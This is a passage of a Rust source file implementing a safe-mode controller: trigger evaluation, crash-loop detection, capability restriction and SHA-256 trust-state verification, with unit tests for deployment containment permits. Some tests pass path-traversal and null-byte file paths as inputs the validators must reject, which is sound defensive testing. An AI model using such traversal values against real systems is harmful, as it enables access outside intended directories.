    /// let mut controller = SafeModeController::with_default_config();
    /// assert!(controller.entry_receipt().is_none());
    /// controller.enter_safe_mode(
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "2026-04-25T00:00:00Z",
    ///     "sha256:trusted",
    ///     Vec::new(),
    /// );
    /// assert!(controller.entry_receipt().is_some());
    /// ```
    pub fn entry_receipt(&self) -> Option<&SafeModeEntryReceipt> {
        self.entry_receipt.as_ref()
    }

    /// Get the list of suspended capability labels (sorted for determinism).
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeController, SafeModeEntryReason};
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.enter_safe_mode(
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "2026-04-25T00:00:00Z",
    ///     "sha256:trusted",
    ///     Vec::new(),
    /// );
    /// assert!(controller.suspended_capabilities().contains(&"outbound_network".to_string()));
    /// ```
    pub fn suspended_capabilities(&self) -> Vec<String> {
        self.restricted_capabilities
            .iter()
            .map(|c| c.label().to_string())
            .collect()
    }

    /// Get current safe-mode status.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeController, SafeModeEntryReason};
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.enter_safe_mode(
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "2026-04-25T00:00:00Z",
    ///     "sha256:trusted",
    ///     Vec::new(),
    /// );
    /// let status = controller.status("2026-04-25T00:02:00Z");
    /// assert!(status.safe_mode_active);
    /// assert_eq!(status.duration_seconds, 120);
    /// ```
    pub fn status(&self, current_timestamp: &str) -> SafeModeStatus {
        if !self.active {
            return SafeModeStatus::inactive();
        }

        let duration = self
            .entry_timestamp
            .as_deref()
            .and_then(|et| {
                // Simplified duration: parse ISO timestamps as epoch seconds.
                parse_duration_between(et, current_timestamp)
            })
            .unwrap_or(0);

        SafeModeStatus {
            safe_mode_active: true,
            entry_reason: self.entry_reason.clone(),
            entry_timestamp: self.entry_timestamp.clone(),
            duration_seconds: duration,
            suspended_capabilities: self.suspended_capabilities(),
            trust_state_hash: self
                .entry_receipt
                .as_ref()
                .map(|r| r.trust_state_hash.clone()),
            unresolved_incidents: self.unresolved_incidents,
            active_flags: self.flags.active_flag_names(),
        }
    }

    /// Get all emitted events.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeController, SafeModeEntryReason};
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.enter_safe_mode(
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "2026-04-25T00:00:00Z",
    ///     "sha256:trusted",
    ///     Vec::new(),
    /// );
    /// assert!(!controller.events().is_empty());
    /// ```
    pub fn events(&self) -> &[SafeModeEvent] {
        &self.events
    }

    /// Take and drain all emitted events.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeController, SafeModeEntryReason};
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.enter_safe_mode(
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "2026-04-25T00:00:00Z",
    ///     "sha256:trusted",
    ///     Vec::new(),
    /// );
    /// let events = controller.take_events();
    /// assert!(!events.is_empty());
    /// assert!(controller.events().is_empty());
    /// ```
    pub fn take_events(&mut self) -> Vec<SafeModeEvent> {
        std::mem::take(&mut self.events)
    }

    /// Get the audit log.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeController, SafeModeEntryReason};
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.enter_safe_mode(
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "2026-04-25T00:00:00Z",
    ///     "sha256:trusted",
    ///     Vec::new(),
    /// );
    /// assert_eq!(controller.audit_log().len(), 1);
    /// ```
    pub fn audit_log(&self) -> &[SafeModeAuditEntry] {
        &self.audit_log
    }

    /// Set unresolved incident count.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeController, SafeModeEntryReason};
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.enter_safe_mode(
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "2026-04-25T00:00:00Z",
    ///     "sha256:trusted",
    ///     Vec::new(),
    /// );
    /// controller.set_unresolved_incidents(2);
    /// assert_eq!(controller.status("2026-04-25T00:00:00Z").unresolved_incidents, 2);
    /// ```
    pub fn set_unresolved_incidents(&mut self, count: u32) {
        self.unresolved_incidents = count;
    }

    /// Get the safe-mode configuration.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeConfig, SafeModeController};
    ///
    /// let config = SafeModeConfig { safe_mode: true, ..SafeModeConfig::default() };
    /// let controller = SafeModeController::new(config);
    /// assert!(controller.config().safe_mode);
    /// ```
    pub fn config(&self) -> &SafeModeConfig {
        &self.config
    }

    /// Determine safe-mode activation from all trigger sources.
    ///
    /// INV-SMO-DETERMINISTIC: Evaluates triggers in strict precedence order.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{
    ///     OperationFlags, SafeModeController, SafeModeEntryReason,
    /// };
    ///
    /// let controller = SafeModeController::with_default_config();
    /// let reason = controller.evaluate_triggers(&OperationFlags::none(), Some("true"), false);
    /// assert_eq!(reason, Some(SafeModeEntryReason::EnvironmentVariable));
    /// ```
    pub fn evaluate_triggers(
        &self,
        flags: &OperationFlags,
        env_value: Option<&str>,
        config_safe_mode: bool,
    ) -> Option<SafeModeEntryReason> {
        // Priority 1: Explicit CLI flag.
        if flags.safe_mode {
            return Some(SafeModeEntryReason::ExplicitFlag);
        }

        // Priority 2: Environment variable.
        if self.config.check_env_var
            && let Some(val) = env_value
            && (val == "1" || val.eq_ignore_ascii_case("true"))
        {
            return Some(SafeModeEntryReason::EnvironmentVariable);
        }

        // Priority 3: Configuration field.
        if config_safe_mode {
            return Some(SafeModeEntryReason::ConfigField);
        }

        // Priority 4: Automatic detection is checked separately.
        None
    }

    /// Check crash loop trigger.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeController, SafeModeEntryReason};
    ///
    /// let controller = SafeModeController::with_default_config();
    /// let reason = controller.check_crash_loop_trigger(3, 60);
    /// assert_eq!(
    ///     reason,
    ///     Some(SafeModeEntryReason::CrashLoop { crash_count: 3, window_secs: 60 })
    /// );
    /// ```
    pub fn check_crash_loop_trigger(
        &self,
        crash_count: u32,
        window_secs: u64,
    ) -> Option<SafeModeEntryReason> {
        if crash_count >= self.config.crash_loop_threshold {
            Some(SafeModeEntryReason::CrashLoop {
                crash_count,
                window_secs,
            })
        } else {
            None
        }
    }

    fn observe_native_crash(
        &mut self,
        record: NativeCrashRecord,
        now: u64,
        state_path: &std::path::Path,
    ) -> anyhow::Result<CrashLoopObservation> {
        use anyhow::Context;

        let was_active = self.active;
        let threshold = self.config.crash_loop_threshold;
        let window_secs = self.config.crash_loop_window_secs;
        let previous = self
            .native_crashes
            .iter()
            .find(|previous| previous.session_nonce == record.session_nonce);
        let duplicate = previous.is_some();
        let conflicting = previous.is_some_and(|previous| !previous.same_observation(&record));
        let previously_retired = previous.is_some_and(|previous| previous.retired);
        let mut tracking_failure = if !(1..=MAX_NATIVE_CRASH_THRESHOLD).contains(&threshold)
            || !(1..=MAX_NATIVE_CRASH_WINDOW_SECS).contains(&window_secs)
        {
            Some(format!(
                "crash-loop configuration requires threshold 1..={MAX_NATIVE_CRASH_THRESHOLD} and window 1..={MAX_NATIVE_CRASH_WINDOW_SECS} seconds"
            ))
        } else if conflicting {
            Some("a retained native session nonce has conflicting observation metadata".to_string())
        } else if now < self.last_native_crash_update_epoch_secs
            || record.observed_at_epoch_secs > now
        {
            Some(
                "system clock moved behind a persisted or incoming native crash observation"
                    .to_string(),
            )
        } else if self.native_crashes.len() > MAX_NATIVE_CRASH_RECORDS {
            Some("persisted native crash history exceeds its record limit".to_string())
        } else {
            None
        };
        let mut counted = false;
        if tracking_failure.is_none() {
            self.native_crashes
                .retain(|crash| crash.in_window(now, window_secs));
            if record.in_window(now, window_secs) {
                if duplicate {
                    counted = !previously_retired;
                } else if self.native_crashes.len() >= MAX_NATIVE_CRASH_RECORDS {
                    tracking_failure = Some(format!(
                        "native crash history reached its {MAX_NATIVE_CRASH_RECORDS}-record limit; recent session identities cannot be evicted safely"
                    ));
                } else {
                    self.native_crashes.push(record.clone());
                    counted = true;
                }
            }
        }
        self.last_native_crash_update_epoch_secs =
            self.last_native_crash_update_epoch_secs.max(now);
        let crashes_in_window = u32::try_from(
            self.native_crashes
                .iter()
                .filter(|crash| {
                    !crash.retired
                        && crash.entrypoint == record.entrypoint
                        && crash.in_window(now, window_secs)
                })
                .count(),
        )
        .context("native crash count exceeds u32")?;
        if !self.active {
            let reason = if let Some(detail) = &tracking_failure {
                Some(SafeModeEntryReason::CrashTrackingFailure {
                    detail: detail.clone(),
                })
            } else {
                self.check_crash_loop_trigger(crashes_in_window, window_secs)
            };
            if let Some(reason) = reason {
                let seconds = i64::try_from(now).context("native crash timestamp exceeds i64")?;
                let timestamp = chrono::DateTime::from_timestamp(seconds, 0)
                    .context("native crash timestamp is outside the supported calendar")?
                    .to_rfc3339_opts(chrono::SecondsFormat::Secs, true);
                // Automatic containment does not claim trust re-verification.
                // The existing degraded entry receipt explicitly has no hash.
                self.enter_degraded_state(reason, &timestamp);
            }
        }
        Ok(CrashLoopObservation {
            session_nonce: record.session_nonce,
            entrypoint: record.entrypoint,
            observed_at_epoch_secs: record.observed_at_epoch_secs,
            crashes_in_window,
            threshold,
            window_secs,
            duplicate,
            counted,
            safe_mode_active: self.active,
            safe_mode_activated: !was_active && self.active,
            state_path: state_path.display().to_string(),
            tracking_failure,
        })
    }

    /// Check epoch mismatch trigger.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeController, SafeModeEntryReason};
    ///
    /// let controller = SafeModeController::with_default_config();
    /// assert_eq!(
    ///     controller.check_epoch_mismatch_trigger(7, 8),
    ///     Some(SafeModeEntryReason::EpochMismatch { local_epoch: 7, peer_epoch: 8 })
    /// );
    /// ```
    pub fn check_epoch_mismatch_trigger(
        &self,
        local_epoch: u64,
        peer_epoch: u64,
    ) -> Option<SafeModeEntryReason> {
        if local_epoch != peer_epoch {
            Some(SafeModeEntryReason::EpochMismatch {
                local_epoch,
                peer_epoch,
            })
        } else {
            None
        }
    }

    /// Compute the restricted capability set for given flags.
    ///
    /// INV-SMO-DETERMINISTIC: Pure function of flags.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{
    ///     Capability, OperationFlags, SafeModeController,
    /// };
    ///
    /// let flags = OperationFlags { safe_mode: false, degraded: false, read_only: true, no_network: true };
    /// let restricted = SafeModeController::compute_restricted_capabilities(&flags);
    /// assert!(restricted.contains(&Capability::TrustLedgerWrites));
    /// assert!(restricted.contains(&Capability::OutboundNetwork));
    /// ```
    pub fn compute_restricted_capabilities(flags: &OperationFlags) -> BTreeSet<Capability> {
        let mut restricted = BTreeSet::new();
        if flags.safe_mode {
            restricted.insert(Capability::ExtensionLoading);
            restricted.insert(Capability::TrustDelegations);
            restricted.insert(Capability::TrustLedgerWrites);
            restricted.insert(Capability::OutboundNetwork);
            restricted.insert(Capability::ScheduledTasks);
            restricted.insert(Capability::NonEssentialListeners);
        }
        if flags.read_only {
            restricted.insert(Capability::TrustLedgerWrites);
        }
        if flags.no_network {
            restricted.insert(Capability::OutboundNetwork);
        }
        if flags.degraded {
            restricted.insert(Capability::ExtensionLoading);
            restricted.insert(Capability::ScheduledTasks);
        }
        restricted
    }

    /// Perform trust re-verification by walking evidence state and computing
    /// a deterministic receipt with anomaly classifications.
    ///
    /// This is the real trust-verification path: it computes a SHA-256 digest
    /// over all evidence entries, verifies the digest against the claimed
    /// trust state hash, checks evidence freshness, and classifies anomalies.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{
    ///     SafeModeController, SafeModeEntryReason, TrustVerificationInput,
    /// };
    ///
    /// let evidence = vec!["entry-a".to_string(), "entry-b".to_string()];
    /// let trust_state_hash = SafeModeController::compute_evidence_digest(&evidence);
    /// let receipt = SafeModeController::verify_trust_state(&TrustVerificationInput {
    ///     trust_state_hash,
    ///     evidence_entries: evidence,
    ///     current_epoch: 10,
    ///     last_evidence_epoch: 9,
    ///     staleness_threshold: 5,
    ///     entry_reason: SafeModeEntryReason::ExplicitFlag,
    ///     timestamp: "2026-04-25T00:00:00Z".to_string(),
    /// });
    /// assert!(receipt.pass);
    /// ```
    pub fn verify_trust_state(input: &TrustVerificationInput) -> SafeModeEntryReceipt {
        let mut inconsistencies = Vec::new();
        let mut anomalies = Vec::new();

        // 1. Evidence ledger must not be empty.
        if input.evidence_entries.is_empty() {
            inconsistencies.push("evidence ledger is empty".to_string());
            anomalies.push(AnomalyClassification::EmptyEvidenceLedger);
        }

        // 2. Trust state hash must not be empty.
        if input.trust_state_hash.is_empty() {
            inconsistencies.push("trust state hash is empty".to_string());
            anomalies.push(AnomalyClassification::MissingTrustHash);
        }

        // 3. Compute digest over all evidence entries and compare.
        let computed_digest = {
            let mut hasher = Sha256::new();
            hasher.update(b"safe_mode_evidence_digest_v1:");
            hasher.update(
                (u64::try_from(input.evidence_entries.len()).unwrap_or(u64::MAX)).to_le_bytes(),
            );
            for (i, entry) in input.evidence_entries.iter().enumerate() {
                hasher.update((i as u64).to_le_bytes());
                hasher.update((u64::try_from(entry.len()).unwrap_or(u64::MAX)).to_le_bytes());
                hasher.update(entry.as_bytes());
                // Validate each entry is non-empty (integrity check).
                if entry.is_empty() {
                    inconsistencies.push(format!("evidence entry {i} is empty"));
                    anomalies.push(AnomalyClassification::EvidenceIntegrityFailure {
                        entry_index: i,
                        detail: "empty evidence entry".to_string(),
                    });
                }
            }
            format!("sha256:{}", hex::encode(hasher.finalize()))
        };

        // 4. Compare computed digest against claimed trust state hash.
        if !input.trust_state_hash.is_empty()
            && !input.evidence_entries.is_empty()
            && !constant_time::ct_eq(&input.trust_state_hash, &computed_digest)
        {
            inconsistencies.push(format!(
                "trust state hash mismatch: expected {}, computed {}",
                input.trust_state_hash, computed_digest
            ));
            anomalies.push(AnomalyClassification::TrustHashMismatch {
                expected: input.trust_state_hash.clone(),
                actual: computed_digest.clone(),
            });
        }

        // 5. Check evidence freshness (staleness detection).
        if input.last_evidence_epoch > 0
            && input
                .current_epoch
                .saturating_sub(input.last_evidence_epoch)
                >= input.staleness_threshold
        {
            inconsistencies.push(format!(
                "evidence frontier stale: last epoch {}, current epoch {}, threshold {}",
                input.last_evidence_epoch, input.current_epoch, input.staleness_threshold
            ));
            anomalies.push(AnomalyClassification::StaleFrontier {
                last_epoch: input.last_evidence_epoch,
                current_epoch: input.current_epoch,
            });
        }

        // 6. Classify entry-reason-specific anomalies.
        anomalies.extend(entry_reason_anomalies(&input.entry_reason));

        SafeModeEntryReceipt::new(
            &input.timestamp,
            input.entry_reason.clone(),
            &input.trust_state_hash,
            inconsistencies,
            anomalies,
        )
    }

    /// Convenience: compute the evidence digest for a set of evidence entries.
    /// This allows callers to produce a matching trust_state_hash.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::SafeModeController;
    ///
    /// let digest = SafeModeController::compute_evidence_digest(&["entry-a".to_string()]);
    /// assert!(digest.starts_with("sha256:"));
    /// ```
    pub fn compute_evidence_digest(evidence_entries: &[String]) -> String {
        let mut hasher = Sha256::new();
        hasher.update(b"safe_mode_evidence_digest_v1:");
        hasher.update((u64::try_from(evidence_entries.len()).unwrap_or(u64::MAX)).to_le_bytes());
        for (i, entry) in evidence_entries.iter().enumerate() {
            hasher.update((i as u64).to_le_bytes());
            hasher.update((u64::try_from(entry.len()).unwrap_or(u64::MAX)).to_le_bytes());
            hasher.update(entry.as_bytes());
        }
        format!("sha256:{}", hex::encode(hasher.finalize()))
    }
}

/// Parse duration in seconds between two RFC-3339 timestamps.
/// Returns `None` if either timestamp cannot be parsed.
fn parse_duration_between(start: &str, end: &str) -> Option<u64> {
    let start_dt = chrono::DateTime::parse_from_rfc3339(start).ok()?;
    let end_dt = chrono::DateTime::parse_from_rfc3339(end).ok()?;
    let duration = end_dt.signed_duration_since(start_dt);
    // Negative duration (end before start) is clamped to 0.
    Some(u64::try_from(duration.num_seconds().max(0)).unwrap_or(u64::MAX))
}

/// Compute a domain-separated hash digest for a trust proof receipt.
fn compute_trust_proof_digest(
    trust_state_hash: &str,
    inconsistencies: &[String],
    anomalies: &[AnomalyClassification],
    timestamp: &str,
) -> String {
    let mut hasher = Sha256::new();
    hasher.update(b"safe_mode_trust_proof_v1:");
    hasher.update((u64::try_from(timestamp.len()).unwrap_or(u64::MAX)).to_le_bytes());
    hasher.update(timestamp.as_bytes());
    hasher.update((u64::try_from(trust_state_hash.len()).unwrap_or(u64::MAX)).to_le_bytes());
    hasher.update(trust_state_hash.as_bytes());
    hasher.update((u64::try_from(inconsistencies.len()).unwrap_or(u64::MAX)).to_le_bytes());
    for inc in inconsistencies {
        hasher.update((u64::try_from(inc.len()).unwrap_or(u64::MAX)).to_le_bytes());
        hasher.update(inc.as_bytes());
    }
    let anomalies_json = serde_json::to_string(anomalies).unwrap_or_default();
    hasher.update((u64::try_from(anomalies_json.len()).unwrap_or(u64::MAX)).to_le_bytes());
    hasher.update(anomalies_json.as_bytes());
    format!("sha256:{}", hex::encode(hasher.finalize()))
}

fn push_bounded<T>(items: &mut Vec<T>, item: T, cap: usize) {
    if cap == 0 {
        return;
    }
    if items.len() >= cap {
        let overflow = items.len().saturating_sub(cap).saturating_add(1);
        items.drain(0..overflow.min(items.len()));
    }
    items.push(item);
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;

    fn block_deploy_capsule_scope(scope: &std::path::Path) -> std::path::PathBuf {
        let state = scope.join(".franken-node/safe-mode/state.json");
        update_persisted_safe_mode(&state, true, |controller| {
            controller.enter_safe_mode(
                SafeModeEntryReason::ExplicitFlag,
                "2026-10-10T00:00:00Z",
                "operator:capsule-containment-test",
                Vec::new(),
            );
            Ok(())
        })
        .unwrap();
        state
    }

    #[test]
    fn relative_execution_at_the_project_root_retains_live_admission() {
        use std::path::Path;

        let directory = tempfile::tempdir().unwrap();
        let project = AdmittedSafeModeProject::capture(directory.path()).unwrap();
        project
            .enforce_relative_execution_scope(Path::new(""))
            .unwrap();
        project
            .enforce_relative_execution_scope(Path::new("nested"))
            .unwrap();
        for invalid in [".", "..", "nested/../sibling", "/"] {
            assert!(
                project
                    .enforce_relative_execution_scope(Path::new(invalid))
                    .is_err()
            );
        }
        block_deploy_capsule_scope(directory.path());
        for path in ["", "nested"] {
            let error = project
                .enforce_relative_execution_scope(Path::new(path))
                .unwrap_err();
            assert!(error.to_string().contains("active safe mode"), "{error}");
        }
    }

    #[test]
    fn deploy_capsule_permit_retains_missing_source_and_both_origin_scopes() {
        for blocked in ["ancestor", "project", "requested", "resolved"] {
            let directory = tempfile::tempdir().unwrap();
            let ancestor = directory.path().canonicalize().unwrap();
            let project = ancestor.join("release");
            std::fs::create_dir(&project).unwrap();
            let requested = std::path::Path::new("selected/app.cjs");
            let resolved = std::path::Path::new("captured/app.cjs");
            let permit =
                ContainmentGate::acquire_deploy_capsule(&project, requested, resolved, None)
                    .unwrap();
            assert_eq!(permit.scope_kind(), ContainmentScopeKind::DeployRelease);
            assert_eq!(permit.project_root(), project.as_path());
            assert_eq!(permit.entrypoint(), Some(project.join(requested).as_path()));
            assert!(!project.join(requested).exists());
            assert!(!project.join(resolved).exists());
            permit.recheck().unwrap();
            let scope = match blocked {
                "ancestor" => ancestor,
                "project" => project.clone(),
                "requested" => project.join("selected"),
                "resolved" => project.join("captured"),
                _ => unreachable!(),
            };
            let state = block_deploy_capsule_scope(&scope);
            let denial = permit.recheck().unwrap_err();
            assert_eq!(denial.scope_kind, ContainmentScopeKind::DeployRelease);
            assert!(denial.reason.contains("active safe mode"), "{denial}");
            assert!(denial.reason.contains(state.to_str().unwrap()), "{denial}");
            assert!(
                ContainmentGate::acquire_deploy_capsule(&project, requested, resolved, None)
                    .is_err(),
                "{blocked}"
            );
        }
    }

    #[test]
    fn capsule_directory_scope_survives_offline_selection_and_recheck() {
        let temp = tempfile::tempdir().unwrap();
        let root = temp.path().canonicalize().unwrap();
        let file = std::path::Path::new("physical/app.cjs");
        let permit = ContainmentGate::acquire_deploy_capsule(&root, file, file, None).unwrap();
        let retained = permit
            .with_capsule_directory(std::path::Path::new("requested/pkg"))
            .unwrap();
        let _controller = block_deploy_capsule_scope(&root.join("requested/pkg"));
        assert!(retained.recheck().is_err());
    }

    #[test]
    fn deploy_capsule_permit_retains_operator_scope_after_anchor_rename() {
        let directory = tempfile::tempdir().unwrap();
        let root = directory.path().canonicalize().unwrap();
        let project = root.join("release");
        let operator = root.join("operator");
        std::fs::create_dir(&project).unwrap();
        std::fs::create_dir_all(operator.join("deployments/app")).unwrap();
        let anchor = operator.join("deployments/app/deployment.lock");
        std::fs::write(&anchor, "").unwrap();
        let requested = std::path::Path::new("retired/app.cjs");
        let resolved = std::path::Path::new("original/app.cjs");
        let permit =
            ContainmentGate::acquire_deploy_capsule(&project, requested, resolved, Some(&anchor))
                .unwrap();
        std::fs::rename(&anchor, operator.join("retained.lock")).unwrap();
        permit.recheck().unwrap();
        let state = block_deploy_capsule_scope(&operator);
        // The release ancestry is clear; the retained supervisor scope must
        // still enforce the action after its original anchor is retired.
        ContainmentGate::acquire_deploy_capsule(&project, requested, resolved, None)
            .unwrap()
            .recheck()
            .unwrap();
        let denial = permit.recheck().unwrap_err();
        assert!(denial.reason.contains(state.to_str().unwrap()), "{denial}");
        assert!(!project.join(requested).exists());
        assert!(!project.join(resolved).exists());
    }

    #[test]
    fn deploy_capsule_permit_refuses_malformed_controller_at_either_origin() {
        for parent in ["selected", "captured"] {
            let directory = tempfile::tempdir().unwrap();
            let project = directory.path().canonicalize().unwrap();
            let requested = std::path::Path::new("selected/app.cjs");
            let resolved = std::path::Path::new("captured/app.cjs");
            let permit =
                ContainmentGate::acquire_deploy_capsule(&project, requested, resolved, None)
                    .unwrap();
            let state = project
                .join(parent)
                .join(".franken-node/safe-mode/state.json");
            std::fs::create_dir_all(state.parent().unwrap()).unwrap();
            std::fs::write(&state, "{\"truncated\":").unwrap();
            let denial = permit.recheck().unwrap_err();
            assert!(denial.reason.contains("invalid safe-mode"), "{denial}");
            assert!(denial.reason.contains(state.to_str().unwrap()), "{denial}");
            assert!(
                ContainmentGate::acquire_deploy_capsule(&project, requested, resolved, None)
                    .is_err()
            );
        }
    }

    #[cfg(unix)]
    #[test]
    fn deploy_capsule_permit_keeps_resolved_scope_when_live_alias_points_elsewhere() {
        let directory = tempfile::tempdir().unwrap();
        let project = directory.path().canonicalize().unwrap();
        std::fs::create_dir(project.join("elsewhere")).unwrap();
        std::os::unix::fs::symlink("elsewhere", project.join("selected")).unwrap();
        let requested = std::path::Path::new("selected/app.cjs");
        let resolved = std::path::Path::new("captured/app.cjs");
        let permit =
            ContainmentGate::acquire_deploy_capsule(&project, requested, resolved, None).unwrap();
        let state = block_deploy_capsule_scope(&project.join("captured"));
        let denial = permit.recheck().unwrap_err();
        assert!(denial.reason.contains(state.to_str().unwrap()), "{denial}");
        assert!(
            ContainmentGate::acquire_deploy_capsule(&project, requested, resolved, None).is_err()
        );
        assert!(!project.join(requested).exists());
        assert!(!project.join(resolved).exists());
    }

    #[test]
    fn deploy_capsule_permit_rejects_unbounded_or_non_normal_origins_and_bad_anchors() {
        let directory = tempfile::tempdir().unwrap();
        let project = directory.path().canonicalize().unwrap();
        let valid = std::path::Path::new("missing/app.cjs");
        for invalid in [
            String::new(),
            ".".into(),
            "./app.cjs".into(),
            "../app.cjs".into(),
            "nested/../app.cjs".into(),
            "nested/./app.cjs".into(),
            "nested//app.cjs".into(),
            "nested/".into(),
            "/outside/app.cjs".into(),
            "nested\\app.cjs".into(),
            "app\0.cjs".into(),
            "x".repeat(4097),
            format!("{}app.cjs", "nested/".repeat(129)),
        ] {
            let invalid = std::path::Path::new(&invalid);
            for (requested, resolved) in [(invalid, valid), (valid, invalid)] {
                assert!(
                    ContainmentGate::acquire_deploy_capsule(&project, requested, resolved, None,)
                        .is_err(),
                    "requested={requested:?} resolved={resolved:?}"
                );
            }
        }
        assert!(
            ContainmentGate::acquire_deploy_capsule(
                &project.join("missing-project"),
                valid,
                valid,
                None,
            )
            .is_err()
        );
        assert!(
            ContainmentGate::acquire_deploy_capsule(
                &project,
                valid,
                valid,
                Some(&project.join("missing.lock")),
            )
            .is_err()
        );
        assert!(
            ContainmentGate::acquire_deploy_capsule(&project, valid, valid, Some(&project))
                .is_err()
        );
    }

    #[test]
    fn retained_operator_scope_controls_external_release_after_anchor_rename() {
        let directory = tempfile::tempdir().unwrap();
        let root = directory.path().canonicalize().unwrap();
        let operator = root.join("operator");
        let release = root.join("external-release");
        std::fs::create_dir_all(operator.join("deployments/app")).unwrap();
        std::fs::create_dir(&release).unwrap();
        let anchor = operator.join("deployments/app/deployment.lock");
        std::fs::write(&anchor, "").unwrap();
        let entrypoint = release.join("app.js");
        std::fs::write(&entrypoint, "console.log('external release');").unwrap();
        let scope = AdmittedSafeModeScope::capture(&anchor).unwrap();
        let retained: AdmittedSafeModeScope =
            serde_json::from_slice(&serde_json::to_vec(&scope).unwrap()).unwrap();
        assert_eq!(retained, scope);
        retained.validate_project_root(&operator).unwrap();
        assert!(retained.validate_project_root(&release).is_err());
        assert!(retained.validate_project_root(&anchor).is_err());
        assert!(
            retained
                .validate_project_root(std::path::Path::new("relative"))
                .is_err()
        );
        assert!(
            retained
                .validate_project_root(&operator.join(".."))
                .is_err()
        );
        std::fs::rename(&anchor, operator.join("retained.lock")).unwrap();
        retained.enforce().unwrap();
        retained.validate_project_root(&operator).unwrap();

        let state_path = operator.join(".franken-node/safe-mode/state.json");
        update_persisted_safe_mode(&state_path, true, |controller| {
            controller.enter_safe_mode(
                SafeModeEntryReason::ExplicitFlag,
                "2026-10-10T00:00:00Z",
                "operator:external-release-test",
                Vec::new(),
            );
            Ok(())
        })
        .unwrap();
        // The release's own ancestry remains unrestricted. Only the retained
        // supervisor scope can observe this operator action.
        enforce_run_safe_mode(&entrypoint).unwrap();
        let error = retained.enforce().unwrap_err().to_string();
        assert!(error.contains("active safe mode"));
        assert!(error.contains(state_path.to_str().unwrap()));

        update_persisted_safe_mode(&state_path, false, |controller| {
            controller
                .exit_safe_mode(
                    &ExitVerification {
                        trust_state_consistent: true,
                        no_unresolved_incidents: true,
                        evidence_ledger_intact: true,
                        operator_confirmed: true,
                    },
                    "operator",
                    "2026-10-10T00:01:00Z",
                )
                .map_err(anyhow::Error::from)
        })
        .unwrap();
        retained.enforce().unwrap();
    }

    #[test]
    fn retained_operator_scope_rejects_malformed_state_and_invalid_wire_paths() {
        let directory = tempfile::tempdir().unwrap();
        let root = directory.path().canonicalize().unwrap();
        let anchor = root.join("deployment.lock");
        std::fs::write(&anchor, "").unwrap();
        let scope = AdmittedSafeModeScope::capture(&anchor).unwrap();
        let state_path = root.join(".franken-node/safe-mode/state.json");
        std::fs::create_dir_all(state_path.parent().unwrap()).unwrap();
        std::fs::write(&state_path, "{\"truncated\":").unwrap();
        assert!(
            scope
                .enforce()
                .unwrap_err()
                .to_string()
                .contains("invalid safe-mode")
        );

        for anchor in [
            "relative.lock".to_string(),
            "/".to_string(),
            "/operator/../different/deployment.lock".to_string(),
            format!("/{}", "x".repeat(4096)),
            format!("/{}deployment.lock", "nested/".repeat(128)),
            "/operator/invalid\0.lock".to_string(),
        ] {
            let malformed: AdmittedSafeModeScope =
                serde_json::from_value(serde_json::json!({"anchor": anchor})).unwrap();
            assert!(malformed.enforce().is_err(), "invalid anchor {anchor:?}");
        }
    }

    #[cfg(unix)]
    #[test]
    fn operator_scope_capture_rejects_missing_directory_and_redirected_anchors() {
        let directory = tempfile::tempdir().unwrap();
        let root = directory.path().canonicalize().unwrap();
        assert!(AdmittedSafeModeScope::capture(&root.join("missing.lock")).is_err());
        assert!(AdmittedSafeModeScope::capture(&root).is_err());
        let anchor = root.join("deployment.lock");
        std::fs::write(&anchor, "").unwrap();
        let alias = root.join("redirected.lock");
        std::os::unix::fs::symlink(&anchor, &alias).unwrap();
        assert!(AdmittedSafeModeScope::capture(&alias).is_err());
        AdmittedSafeModeScope::capture(&anchor).unwrap();
    }

    #[test]
    fn admitted_safe_mode_scope_survives_entrypoint_rename() {
        let directory = tempfile::tempdir().unwrap();
        let root = directory.path().canonicalize().unwrap();
        let nested = root.join("nested");
        std::fs::create_dir(&nested).unwrap();
        let entrypoint = nested.join("app.js");
        std::fs::write(&entrypoint, "console.log('loaded');").unwrap();
        let admitted = entrypoint.canonicalize().unwrap();
        enforce_run_safe_mode(&admitted).unwrap();
        std::fs::rename(&entrypoint, nested.join("renamed.js")).unwrap();
        enforce_admitted_run_safe_mode(&admitted).unwrap();

        let state_path = root.join(".franken-node/safe-mode/state.json");
        update_persisted_safe_mode(&state_path, true, |controller| {
            controller.enter_safe_mode(
                SafeModeEntryReason::ExplicitFlag,
                "2026-10-10T00:00:00Z",
                "operator:test",
                Vec::new(),
            );
            Ok(())
        })
        .unwrap();
        let error = enforce_admitted_run_safe_mode(&admitted).unwrap_err();
        assert!(error.to_string().contains("active safe mode"));
        assert!(error.to_string().contains(state_path.to_str().unwrap()));
    }

    #[test]
